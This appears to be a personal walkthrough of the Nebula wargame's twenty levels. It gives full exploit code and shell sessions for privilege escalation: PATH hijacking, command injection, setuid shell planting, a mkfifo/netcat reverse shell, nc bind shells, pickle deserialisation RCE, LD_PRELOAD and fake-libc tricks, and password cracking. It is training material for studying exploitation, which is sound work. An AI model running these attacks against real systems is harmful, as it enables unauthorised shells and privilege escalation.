> https://exploit.education/nebula/

## 0

Using `find / -type f -name flag00 2>/dev/null` I found a suspicious file: `/bin/.../flag00`. Running this, I get:
```bash
level00@nebula:~$ /bin/.../flag00
Congrats, now run getflag to get your flag!
flag00@nebula:~$ getflag
You have successfully executed getflag on a target account
```

## 1

The vulnerability is that the program runs `echo`, and not `/bin/echo`. usually it's the same, but I can override this:
```bash
level01@nebula:~$ ln -s /bin/getflag echo
level01@nebula:~$ export PATH=/home/level01:$PATH
level01@nebula:~$ /home/flag01/flag01
You have successfully executed getflag on a target account
```

## 2

The developer relied too much on the fact the `echo` turns everything after it to a string.
```bash
level02@nebula:~$ USER=";getflag"
level02@nebula:~$ /home/flag02/flag02
about to call system("/bin/echo ;getflag is cool")

You have successfully executed getflag on a target account
```

## 3

```bash
level03@nebula:~$ cd /home/flag03
level03@nebula:/home/flag03$ ls
writable.d  writable.sh
level03@nebula:/home/flag03$ cat writable.sh
#!/bin/sh

for i in /home/flag03/writable.d/* ; do
        (ulimit -t 5; bash -x "$i")
        rm -f "$i"
done
```

We see the script runs then deletes everything in `/home/flag03/writable.d/`. So if we add a script that gives us `flag03` permissions:
```bash
level03@nebula:~$ cd /tmp
level03@nebula:/tmp$ touch shell.c
level03@nebula:/tmp$ nano shell.c
level03@nebula:/tmp$ touch task
level03@nebula:/tmp$ nano task
level03@nebula:/tmp$ cp task /home/flag03/writable.d/task
```

Where

```bash
flag03@nebula:/tmp$ cat task
gcc -o /home/flag03/shell /tmp/shell.c
chmod 4777 /home/flag03/shell
flag03@nebula:/tmp$ cat shell.c
```
```c
#include <stdlib.h>
#include <unistd.h>

int main(int argc, char **argv, char **envp) {
  gid_t gid;
  uid_t uid;

  gid = getegid();
  uid = geteuid();

  setresgid(gid, gid, gid);
  setresuid(uid, uid, uid);

  system("/bin/bash");
}
```

After some time:
```bash
level03@nebula:/tmp$ ls /home/flag03
shell  writable.d  writable.sh
level03@nebula:/tmp$ /home/flag03/shell
flag03@nebula:/tmp$ getflag
You have successfully executed getflag on a target account
```

## 4

Just like Nebula level 1, we can bypass with
```bash
level04@nebula:~$ ln -s /home/flag04/token smth
level04@nebula:~$ ls
smth
level04@nebula:~$ /home/flag04/flag04 smth
06508b5e-8909-4f38-b630-fdb148a848a2
level04@nebula:~$ su flag04
Password:
sh-4.2$ getflag
You have successfully executed getflag on a target account
```

## 5

```bash
level05@nebula:~$ ls -la
total 5
drwxr-x--- 1 level05 level05   60 2026-10-26 13:20 .
drwxr-xr-x 1 root    root     180 2012-08-27 07:18 ..
-rw-r--r-- 1 level05 level05  220 2011-05-18 02:54 .bash_logout
-rw-r--r-- 1 level05 level05 3353 2011-05-18 02:54 .bashrc
drwx------ 2 level05 level05   60 2026-10-26 13:20 .cache
-rw-r--r-- 1 level05 level05  675 2011-05-18 02:54 .profile
drwx------ 2 level05 level05    3 2012-08-27 07:15 .ssh
level05@nebula:~$ ls -la /home/flag05/.backup
total 2
drwxr-xr-x 2 flag05 flag05    42 2011-11-20 20:13 .
drwxr-x--- 4 flag05 level05   93 2012-08-18 06:56 ..
-rw-rw-r-- 1 flag05 flag05  1826 2011-11-20 20:13 backup-19072011.tgz
```

We see that we have read permissions for `backup-19072011.tgz`, so I did `cat /home/flag05/.backup/backup-19072011.tgz | base64`
and then localy decoded it, unzipped, and extracted the `id_rsa` file. Then,
```bash
level05@nebula:~$ chmod 600 id_rsa
level05@nebula:~$ ssh -i id_rsa flag05@127.0.0.1
.
.
.
flag05@nebula:~$ getflag
You have successfully executed getflag on a target account
```

## 6

When running `ls` in `/home/flag06` I see there is nothing there. After some research, I found out that in old systems the encrypted passwords where stored in `/etc/passwd`, so I ran
```bash
flag06@nebula:~$ cat /etc/passwd | grep flag06
flag06:ueqwOCnSGdsuM:993:993::/home/flag06:/bin/sh
```
We got something! Putting into John The Ripper:
```bash
erri4@Erri4:/mnt/c/users/erri4/downloads$ echo flag06:ueqwOCnSGdsuM:993:993::/home/flag06:/bin/sh > file.txt
erri4@Erri4:/mnt/c/users/erri4/downloads$ john file.txt
Warning: detected hash type "descrypt", but the string is also recognized as "descrypt-opencl"
Use the "--format=descrypt-opencl" option to force loading these as that type instead
Using default input encoding: UTF-8
Loaded 1 password hash (descrypt, traditional crypt(3) [DES 512/512 AVX512F])
Will run 8 OpenMP threads
Note: Passwords longer than 8 truncated (property of the hash)
Proceeding with single, rules:Single
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
Almost done: Processing the remaining buffered candidate passwords, if any.
Warning: Only 663 candidates buffered for the current salt, minimum 4096 needed for performance.
0g 0:00:00:00 DONE 1/3 (2026-10-27 21:08) 0g/s 44200p/s 44200c/s 44200C/s flag06..Flag0659
Proceeding with wordlist:/snap/john-the-ripper/current/bin/password.lst
Enabling duplicate candidate password suppressor
hello            (flag06)
1g 0:00:00:00 DONE 2/3 (2026-10-27 21:08) 3.704g/s 171785p/s 171785c/s 171785C/s 123456..hotgirl2
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```
We see the password of the user `flag06` is simply `hello`, so I can just log into that account and run getflag:
```bash
flag06@nebula:~$ getflag
You have successfully executed getflag on a target account
```

## 7

Looking at `thttpd.conf`, it said 
`# This file is for thttpd processes created by /etc/init.d/thttpd`.
After searching online, I found out `thttpd` is for an HTTP server, and from `thttpd.conf` I learn it's running on port `7007`, so I can just access `http://192.168.68.80:7007/index.cgi?Host={host}` from chrome instead of running `/home/flag07/index.cgi Host={host}`. I notice that the program does not parse the Host parameter, it just pastes it so using `;` I can exploit this:
accessing `http://192.168.68.80:7007/index.cgi?Host=%3Bwhoami` displays `flag07` so I can just access `http://192.168.68.80:7007/index.cgi?Host=%3Bgetflag` and indeed I see `You have successfully executed getflag on a target account`

## 8

Base64 strikes again! Using `cat capture.pcap | base64` then using python on my machine to recunstruct the file we get a pcap file. Analyzing it, I found a packet containing `Password:` (asking for password) so I collected the data bytes from the next few packets and got:
```py
>>> x = '6261636b646f6f727f7f7f3030526d387f6174650d000d0a01'
>>> bytes.fromhex(x)
b'backdoor\x7f\x7f\x7f00Rm8\x7fate\r\x00\r\n\x01'
```
Knowing that `\x7f` is the `DELETE` character (the user pressed backspace) and `\r` is `ENTER`, we get that the password is acutally `backd00Rmate` so we can just log into flag08:
```bash
level08@nebula:/home/flag08$ su flag08
Password:
sh-4.2$ getflag
You have successfully executed getflag on a target account
```

## 9

`preg_replace` uses regualr expression matching then replacing. The `e` at the end of `$contents = preg_replace("/(\[email (.*)\])/e", "spam(\"\\2\")", $contents);` tells us this uses `PREG_REPLACE_EVAL` which is vulnerable to injections. For example:
```bash
level09@nebula:/home/flag09$ echo "[email {\${system(sh)}}]" > /tmp/file.txt
level09@nebula:/home/flag09$ cat /tmp/file.txt
[email {${system(sh)}}]
level09@nebula:/home/flag09$ ./flag09 /tmp/file.txt
PHP Notice:  Undefined offset: 2 in /home/flag09/flag09.php on line 22
PHP Notice:  Use of undefined constant sh - assumed 'sh' in /home/flag09/flag09.php(15) : regexp code on line 1
sh-4.2$ getflag
You have successfully executed getflag on a target account
```

## 10

Running `ls -la` in `~` reveals a file named `x`. `cat x` and filtering all the invisible characters reveals the password for user `flag10`: `615a2ce1-b2b5-4c76-8eed-8aa5c4015c27`
```bash
level10@nebula:~$ su flag10
Password:
sh-4.2$ getflag
You have successfully executed getflag on a target account
```

## 11

Reading the source code given, I see that it writes to some random file, but we can predict it and make it write an ssh key to there:

`exploit.c`:
```c
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include <sys/types.h>
#include <fcntl.h>
#include <stdio.h>
#include <sys/mman.h>

void getrand(char **path, int pid, int time)
{
    char *tmp;
    int fd;

    srandom(time);

    tmp = getenv("TEMP");

    asprintf(path, "%s/%d.%c%c%c%c%c%c", tmp, pid,
        'A' + (random() % 26), '0' + (random() % 10),
        'a' + (random() % 26), 'A' + (random() % 26),
        '0' + (random() % 10), 'a' + (random() % 26));
}

int main(int argc, char **argv)
{
    char line[256];
    char buf[2048] = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDiXL8q1ehvJanDxk4CpzrFHJmCM6MMPWkqPYlxAd1NZ7m9djA3Yn/zlubEbYDoPkYlq3f8eqwgzN6PQs3OhynDwzvZkBwBd30bMnPdCp4J3tPvM/UGOYV5R9pmwnMaUzLSdbT718AYGHTaWiX9j6nOYjMCg1S/zUIXykD+xlsUHcDrqs1KUHGZADoSPSkV5uEtFNqJ6I3BXaUtPm5JzwI8BF0BO3+tIcnTT8aWARLGZ/wZqx50Ia9gX0b3AM1brAStJfKy3dInRy9dFgmopZOazDI/1y0rmhSw+672zex6UVY+7tLEsOKp1bK+GHCWgpOxJHud8RTIUGpl4lEgjgNr level11@nebula";

    int pid;
    int fd;
    char *path;
    FILE* stream;

    pid = getpid() + 1;
    getrand(&path, pid, time(NULL));
    symlink("/home/flag11/.ssh/authorized_keys", path);
    fprintf(stdout, "Content-Length: 2048\n%s", buf);
}
```

```bash
level11@nebula:~$ gcc -o exploit ./exploit.c
level11@nebula:~$ ./exploit | /home/flag11/flag11
blue = 2048, length = 2048, pink = 395
blue = 1653, length = 2048, pink = 0
flag11: fread fail(blue = 1653, length = 2048): Operation not permitted
level11@nebula:~$ ssh -i ./.ssh/id_rsa flag11@127.0.0.1

      _   __     __          __
     / | / /__  / /_  __  __/ /___ _
    /  |/ / _ \/ __ \/ / / / / __ `/
   / /|  /  __/ /_/ / /_/ / / /_/ /
  /_/ |_/\___/_.___/\__,_/_/\__,_/

    exploit-exercises.com/nebula

flag11@nebula:~$ whoami
flag11
flag11@nebula:~$ getflag
You have successfully executed getflag on a target account
```

## 12

That one was easy, a simple shell injection:
```bash
level12@nebula:~$ telnet localhost 50001
Trying 127.0.0.1...
Connected to localhost.
Escape character is '^]'.
Password: echo asd; rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc -l 127.0.0.1 1234 > /tmp/f; echo asd
```
And then:
```bash
level12@nebula:~$ nc 127.0.0.1 1234
sh: no job control in this shell
sh-4.2$ whoami
whoami
flag12
sh-4.2$ getflag
getflag
You have successfully executed getflag on a target account
```

## 13

We can overwrite `getuid` with preloading a shared object:
```c
int getuid() {
    return 1000;
}
```
```bash
level13@nebula:~$ cp /home/flag13/flag13 /home/level13/flag13
level13@nebula:~$ nano file.c
level13@nebula:~$ gcc -shared -fPIC -o file.so file.c
level13@nebula:~$ LD_PRELOAD=./gile.so ./flag13
ERROR: ld.so: object './gile.so' from LD_PRELOAD cannot be preloaded: ignored.
Security failure detected. UID 1014 started us, we expect 1000
The system administrators will be notified of this violation
level13@nebula:~$ LD_PRELOAD=./file.so ./flag13
your token is b705702b-76a8-42b0-8844-3adabbe5ac58
level13@nebula:~$ su flag13
Password:
sh-4.2$ whoami
flag13
sh-4.2$ getflag
You have successfully executed getflag on a target account
```

## 14

After messing a bit with the encryptor, it's pretty simple: `string[i] += i`.
To decrypt:
```py
>>> for i in range(len(token)):
...     print(chr((ord(token[i]) - i)),end='')
... print()
8457c118-887c-4e40-a5a6-33a25353165
```

Then:
```bash
level14@nebula:~$ su flag14
Password:
sh-4.2$ whoami
flag14
sh-4.2$ getflag
You have successfully executed getflag on a target account
```

## 15

As per the instructions, we run with `strace`:
```
execve("./flag15", ["./flag15"], [/* 19 vars */]) = 0
brk(0)                                  = 0x86ed000
access("/etc/ld.so.nohwcap", F_OK)      = -1 ENOENT (No such file or directory)
mmap2(NULL, 8192, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0) = 0xb775c000
access("/etc/ld.so.preload", R_OK)      = -1 ENOENT (No such file or directory)
open("/var/tmp/flag15/tls/i686/sse2/cmov/libc.so.6", O_RDONLY) = -1 ENOENT (No such file or directory)
stat64("/var/tmp/flag15/tls/i686/sse2/cmov", 0xbfc43de4) = -1 ENOENT (No such file or directory)
open("/var/tmp/flag15/tls/i686/sse2/libc.so.6", O_RDONLY) = -1 ENOENT (No such file or directory)
stat64("/var/tmp/flag15/tls/i686/sse2", 0xbfc43de4) = -1 ENOENT (No such file or directory)
open("/var/tmp/flag15/tls/i686/cmov/libc.so.6", O_RDONLY) = -1 ENOENT (No such file or directory)
stat64("/var/tmp/flag15/tls/i686/cmov", 0xbfc43de4) = -1 ENOENT (No such file or directory)
open("/var/tmp/flag15/tls/i686/libc.so.6", O_RDONLY) = -1 ENOENT (No such file or directory)
stat64("/var/tmp/flag15/tls/i686", 0xbfc43de4) = -1 ENOENT (No such file or directory)
open("/var/tmp/flag15/tls/sse2/cmov/libc.so.6", O_RDONLY) = -1 ENOENT (No such file or directory)
stat64("/var/tmp/flag15/tls/sse2/cmov", 0xbfc43de4) = -1 ENOENT (No such file or directory)
open("/var/tmp/flag15/tls/sse2/libc.so.6", O_RDONLY) = -1 ENOENT (No such file or directory)
stat64("/var/tmp/flag15/tls/sse2", 0xbfc43de4) = -1 ENOENT (No such file or directory)
open("/var/tmp/flag15/tls/cmov/libc.so.6", O_RDONLY) = -1 ENOENT (No such file or directory)
stat64("/var/tmp/flag15/tls/cmov", 0xbfc43de4) = -1 ENOENT (No such file or directory)
open("/var/tmp/flag15/tls/libc.so.6", O_RDONLY) = -1 ENOENT (No such file or directory)
stat64("/var/tmp/flag15/tls", 0xbfc43de4) = -1 ENOENT (No such file or directory)
open("/var/tmp/flag15/i686/sse2/cmov/libc.so.6", O_RDONLY) = -1 ENOENT (No such file or directory)
stat64("/var/tmp/flag15/i686/sse2/cmov", 0xbfc43de4) = -1 ENOENT (No such file or directory)
open("/var/tmp/flag15/i686/sse2/libc.so.6", O_RDONLY) = -1 ENOENT (No such file or directory)
stat64("/var/tmp/flag15/i686/sse2", 0xbfc43de4) = -1 ENOENT (No such file or directory)
open("/var/tmp/flag15/i686/cmov/libc.so.6", O_RDONLY) = -1 ENOENT (No such file or directory)
stat64("/var/tmp/flag15/i686/cmov", 0xbfc43de4) = -1 ENOENT (No such file or directory)
open("/var/tmp/flag15/i686/libc.so.6", O_RDONLY) = -1 ENOENT (No such file or directory)
stat64("/var/tmp/flag15/i686", 0xbfc43de4) = -1 ENOENT (No such file or directory)
open("/var/tmp/flag15/sse2/cmov/libc.so.6", O_RDONLY) = -1 ENOENT (No such file or directory)
stat64("/var/tmp/flag15/sse2/cmov", 0xbfc43de4) = -1 ENOENT (No such file or directory)
open("/var/tmp/flag15/sse2/libc.so.6", O_RDONLY) = -1 ENOENT (No such file or directory)
stat64("/var/tmp/flag15/sse2", 0xbfc43de4) = -1 ENOENT (No such file or directory)
open("/var/tmp/flag15/cmov/libc.so.6", O_RDONLY) = -1 ENOENT (No such file or directory)
stat64("/var/tmp/flag15/cmov", 0xbfc43de4) = -1 ENOENT (No such file or directory)
open("/var/tmp/flag15/libc.so.6", O_RDONLY) = -1 ENOENT (No such file or directory)
stat64("/var/tmp/flag15", {st_mode=S_IFDIR|0775, st_size=40, ...}) = 0
open("/etc/ld.so.cache", O_RDONLY)      = 3
fstat64(3, {st_mode=S_IFREG|0644, st_size=33815, ...}) = 0
mmap2(NULL, 33815, PROT_READ, MAP_PRIVATE, 3, 0) = 0xb7753000
close(3)                                = 0
access("/etc/ld.so.nohwcap", F_OK)      = -1 ENOENT (No such file or directory)
open("/lib/i386-linux-gnu/libc.so.6", O_RDONLY) = 3
read(3, "\177ELF\1\1\1\0\0\0\0\0\0\0\0\0\3\0\3\0\1\0\0\0p\222\1\0004\0\0\0"..., 512) = 512
fstat64(3, {st_mode=S_IFREG|0755, st_size=1544392, ...}) = 0
mmap2(NULL, 1554968, PROT_READ|PROT_EXEC, MAP_PRIVATE|MAP_DENYWRITE, 3, 0) = 0x519000
mmap2(0x68f000, 12288, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_FIXED|MAP_DENYWRITE, 3, 0x176) = 0x68f000
mmap2(0x692000, 10776, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_FIXED|MAP_ANONYMOUS, -1, 0) = 0x692000
close(3)                                = 0
mmap2(NULL, 4096, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0) = 0xb7752000
set_thread_area({entry_number:-1 -> 6, base_addr:0xb77528d0, limit:1048575, seg_32bit:1, contents:0, read_exec_only:0, limit_in_pages:1, seg_not_present:0, useable:1}) = 0
mprotect(0x68f000, 8192, PROT_READ)     = 0
mprotect(0x8049000, 4096, PROT_READ)    = 0
mprotect(0x964000, 4096, PROT_READ)     = 0
munmap(0xb7753000, 33815)               = 0
fstat64(1, {st_mode=S_IFCHR|0620, st_rdev=makedev(136, 0), ...}) = 0
mmap2(NULL, 4096, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0) = 0xb775b000
write(1, "strace it!\n", 11strace it!
)            = 11
exit_group(11)                          = ?
```
We see a lot of attempts to open `libc.so.6` in various locations. Fortunately `/var/tmp/flag15` is writeable so we can create our own `libc.so.6`:
```c
#include <linux/unistd.h>

void __cxa_finalize (void *d) {
    return;
}

int __libc_start_main(int (*main) (int, char **, char **), int argc, char *argv, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void *stack_end) {
  setresuid(geteuid(),geteuid(),geteuid());
  system("/bin/sh");
}
```

```bash
level15@nebula:~$ echo "GLIBC_2.0 { };" >version;gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic -o /var/tmp/flag15/libc.so.6 ~/file.c
level15@nebula:~$ /home/flag15/flag15
sh-4.2$ whoami
flag15
sh-4.2$ getflag
You have successfully executed getflag on a target account
```

## 16

This is another command injection, at
```perl
@output = `egrep "^$username" /home/flag16/userdb.txt 2>&1`;
```

```bash
level16@nebula:~$ nano /tmp/SCRIPT
#!/bin/sh
nc.traditional -l -p 4444 -e /bin/sh
level16@nebula:~$ chmod +x /tmp/SCRIPT
level16@nebula:~$ exit
logout
Connection to 192.168.68.76 closed.
(wsl) erri4@Erri4:/mnt/c/Users/Erri4/Downloads$ nc 192.168.68.76 1616
GET /index.cgi?username="`/*/SCRIPT`"&password=pass
Content-type: text/html
```

Then
```bash
(wsl) erri4@Erri4:/mnt/c/Users/Erri4/Downloads$ nc 192.168.68.76 4444
ls
index.cgi
thttpd.conf
userdb.txt
whoami
flag16
getflag
You have successfully executed getflag on a target account
```

## 17

Just like the python simulation, we abuse pickle's `__reduce__` function:
```py
import pickle
import os

class Exploit(object):
  def __reduce__(self):
    return (os.system,
            (('nc.traditional -l -p 4445 -e /bin/sh'),))

dmp = pickle.dumps(Exploit())
print(dmp)
```

```bash
level17@nebula:~$ nano ~/pickled.py
level17@nebula:~$ python pickled.py | nc 127.0.0.1 10007
Accepted connection from 127.0.0.1:47369
```

Then:
```bash
(wsl) erri4@Erri4:/mnt/c/Users/Erri4$ nc 192.168.68.76 4445
whoami
flag17
getflag
You have successfully executed getflag on a target account
```

## 18

The program always sets `globals.loggedin = 1;` if the file cannot be opened, and it cannot be opened if the program has too much file descriptors.
The program does not close opened files, so we can check the limit:
```bash
level18@nebula:~$ ulimit -n
1024
```


Then we can generate a set of commands:
```bash
level18@nebula:~$ python -c "print 'login 123\n'*1021" > ./commands.txt
level18@nebula:~$ python -c "print 'closelog\n'" >> ./commands.txt
level18@nebula:~$ python -c "print 'shell\n'" >> ./commands.txt
level18@nebula:~$ cd /home/flag18
level18@nebula:/home/flag18$ cat /home/level18/commands.txt | ./flag18 --debug /dev/tty
./flag18: invalid option -- '-'
whoami
flag18
getflag
You have successfully executed getflag on a target account
```

## 19

The program gets a command, and if it's parent process is root it executes then command.
When a process is ran from another process, it has the same parent id as the other program.
When a child process is still running but it's parent process died, the child process is adopted by the `init` process (which has parent id 0).

We can make a program that forks itself, waits until the parent dies, then executes the `flag19` program:
`shell.c`:
```c
#include <stdlib.h>
#include <unistd.h>

int main(int argc, char **argv, char **envp) {
  gid_t gid;
  uid_t uid;

  gid = getegid();
  uid = geteuid();

  setresgid(gid, gid, gid);
  setresuid(uid, uid, uid);

  system("/bin/bash");
}
```
`exploit.c`:
```c
#include <sys/types.h>
#include <unistd.h>

int main(int argc, char **argv, char **envp) {

    pid_t child = fork();
    if (child == 0) {
        sleep(3); // wait for parent to die
        char *args[] = {"/bin/sh", "-c", "gcc /home/level19/shell.c -o /home/flag19/shell; chmod 4777 /home/flag19/shell", NULL};
        execve("/home/flag19/flag19", args, envp);
    }

    return 0;
}
```

```bash
level19@nebula:~$ gcc -o /home/level19/exploit /home/level19/exploit.c
level19@nebula:~$ /home/level19/exploit
level19@nebula:~$ ls /home/flag19
flag19  shell
level19@nebula:~$ /home/flag19/shell
flag19@nebula:~$ whoami
flag19
flag19@nebula:~$ getflag
You have successfully executed getflag on a target account
```